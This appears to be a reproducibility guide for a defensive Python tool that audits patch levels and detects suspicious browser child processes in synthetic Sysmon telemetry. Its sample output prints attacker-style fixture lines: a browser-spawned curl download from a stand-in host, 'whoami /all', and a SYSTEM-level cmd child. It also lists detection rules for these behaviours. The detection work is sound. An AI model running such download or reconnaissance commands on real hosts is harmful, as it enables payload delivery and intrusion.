# Demonstration & Reproducibility Guide (`DEMO.md`)

This guide walks through reproducing every test, offline patch audit, synthetic telemetry analysis, report generation run, and SHA-256 integrity check on macOS or Linux using Python 3.11+. All commands and outputs below are **authentic runs captured directly from the working repository** on macOS (`MacBook Pro M4 Pro`).

---

## 1. Environment Setup

BlueMoon Sentinel's runtime (`src/`) uses **only the Python 3.11+ standard library**. Create an optional virtual environment only if you also wish to run `pytest` alongside `unittest`:

```bash
git clone https://github.com/poorvanshtonk/bluemoon-sentinel.git
cd bluemoon-sentinel

python3 -m venv .venv
./.venv/bin/pip install -r requirements.txt
```

---

## 2. Running the Automated Test Suites

Run with standard-library `unittest` (zero external dependencies):

```bash
python3 -m unittest discover -s tests -v
```

Actual output summary:

```text
Ran 23 tests in 0.010s

OK
```

Run with `pytest` inside `.venv`:

```bash
./.venv/bin/pytest -v
```

Actual output summary:

```text
collected 23 items
...
============================== 23 passed in 0.04s ==============================
```

![Automated Pytest Regression Suite Execution on macOS](assets/pytest-regression-suite.png)

---

## 3. Running the Read-Only Host & Synthetic Windows Inventory Audit

Audit the local development host alongside the synthetic Windows 11 Build `22000` inventory fixture:

```bash
python3 -m src.main audit --windows-inventory fixtures/synthetic_windows_inventory.json
```

Actual excerpt from output:

```json
{
  "schema": "bluemoon-sentinel-patch-audit-v1",
  "chain_intersections": [
    {
      "target_scope": "local_host",
      "stage1_status": "outdated_below_verified_baseline",
      "stage2_status": "outdated_below_verified_baseline",
      "stage3_status": "not_applicable_host_os",
      "full_chain_status": "partial_browser_exposure_non_windows_host",
      "confidence": "High confidence"
    },
    {
      "target_scope": "offline_windows_inventory",
      "stage1_status": "outdated_below_verified_baseline",
      "stage2_status": "outdated_below_verified_baseline",
      "stage3_status": "unknown_requires_kb_verification",
      "full_chain_status": "browser_stages_outdated_kernel_kb_unverified",
      "confidence": "Low confidence"
    }
  ],
  "windows_validation_executed_live": false
}
```

![Read-Only Host and Offline Windows 3-CVE Chain Intersection Audit](assets/patch-intersection-audit.png)

---

## 4. Analysing Synthetic JSON & XML Sysmon Telemetry

Run offline lineage summarization and behavioral detection across both JSON and Windows Event XML fixtures:

```bash
python3 -m src.main analyze fixtures/synthetic_events.json fixtures/synthetic_events.xml
```

Actual output:

```text
Telemetry Source : fixtures/synthetic_events.json (json)
Events Analyzed  : 6 process creation / 6 total
Window (UTC)     : 2026-09-02T09:14:55Z -> 2026-09-02T09:16:30Z
Observed Hosts   : LAB-WIN11-01
Browser Children : 4 total (2 suspicious)
  [1] 2026-09-02T09:16:10Z | chrome.exe -> whoami.exe | IL=Medium | cmd=whoami.exe /all
  [2] 2026-09-02T09:16:22Z | chrome.exe -> cmd.exe | IL=System | cmd=cmd.exe /c echo synthetic-post-compromise-check

Telemetry Source : fixtures/synthetic_events.xml (xml)
Events Analyzed  : 2 process creation / 2 total
Window (UTC)     : 2026-09-03T14:20:00.125000Z -> 2026-09-03T14:20:18.400000Z
Observed Hosts   : LAB-WIN11-02
Browser Children : 2 total (1 suspicious)
  [1] 2026-09-03 14:20:18.400 | msedge.exe -> curl.exe | IL=Medium | cmd=curl.exe https://example.invalid/synthetic-artifact.bin -o C:\Temp\test.tmp

Detections triggered: 4
  - [CRITICAL / high] BM-DET-003 (Sandboxed Renderer Spawning Non-Browser Process) @ 2026-09-02T09:16:10Z
  - [HIGH / high] BM-DET-001 (Browser Spawning Command Interpreter) @ 2026-09-02T09:16:22Z
  - [CRITICAL / high] BM-DET-004 (Browser Child Executing at Elevated or SYSTEM Context) @ 2026-09-02T09:16:22Z
  - [HIGH / medium] BM-DET-002 (Browser Direct Transfer Utility Invocation) @ 2026-09-03 14:20:18.400
```

---

## 5. Generating the Complete Assessment Reports & Evidence Manifest

```bash
python3 -m src.main run \
  --telemetry fixtures/synthetic_events.json fixtures/synthetic_events.xml \
  --windows-inventory fixtures/synthetic_windows_inventory.json \
  --json-out reports/automated-assessment.json \
  --md-out reports/automated-assessment.md \
  --manifest-out evidence/evidence_manifest.json
```

Actual output:

```json
{
  "status": "completed",
  "findings_count": 4,
  "outputs": {
    "json": "reports/automated-assessment.json",
    "markdown": "reports/automated-assessment.md",
    "manifest": "evidence/evidence_manifest.json"
  }
}
```

---

## 6. Understanding the Output

- **Benign Noise Suppression:** Notice `synthetic_events.json` contains 6 events and `synthetic_events.xml` contains 2 events, including benign `explorer.exe -> notepad.exe`, normal `chrome.exe -> chrome.exe --type=renderer`, `msedge.exe -> msedge.exe --type=gpu-process`, and `chrome.exe -> GoogleUpdate.exe` running as `NT AUTHORITY\SYSTEM`. None of those benign baselines trigger false alerts.
- **`ProcessGuid` Descendant Join:** Event `1005` (`chrome.exe -> cmd.exe`, GUID `{...0030}`) is automatically linked to Event `1006` (`cmd.exe -> curl.exe https://example.invalid/...`, `ParentProcessGuid` `{...0030}`) occurring 8 seconds later on `LAB-WIN11-01`, elevating `BM-DET-001` confidence from `medium` to `high`.
- **Epistemic Guardrail:** Every alert in `reports/automated-assessment.json` includes `"cve_exploitation_proven": false`, ensuring analysts treat synthetic/behavioral alerts as suspicious process lineage rather than proof of CVE exploitation.

---

## 7. Verifying Evidence SHA-256 Hashes

Verify every file recorded in `evidence/evidence_manifest.json` using `shasum -a 256` (macOS/Linux):

```bash
shasum -a 256 \
  config/patch_baselines.json \
  config/detection_rules.json \
  fixtures/synthetic_windows_inventory.json \
  fixtures/synthetic_events.json \
  fixtures/synthetic_events.xml
```

Actual output (matching `evidence/evidence_manifest.json` 1:1):

```text
dbae810ef8bef339e4f56fccf99b7984cf74b01e5e47169e82bc2879c64f63d3  config/patch_baselines.json
5aec4034674262a4c76be10bd6cd27e7e48d04d97a212d30871f89431ca670e8  config/detection_rules.json
6e8e3292d434032232f5a01d700a9727b63a29505199cb382c30d81fbb045a7b  fixtures/synthetic_windows_inventory.json
8362ce657efadf409d142947ed617e5b3e5085de87149d41acb14b86d91b4f72  fixtures/synthetic_events.json
62de81a9adde9d3b6adc367abfe2e4ea58bc12f81594c55481edc97a0dbbddb1  fixtures/synthetic_events.xml
```

![Offline Sysmon Telemetry Detection and SHA-256 Hash Verification](assets/telemetry-detection-and-hashes.png)
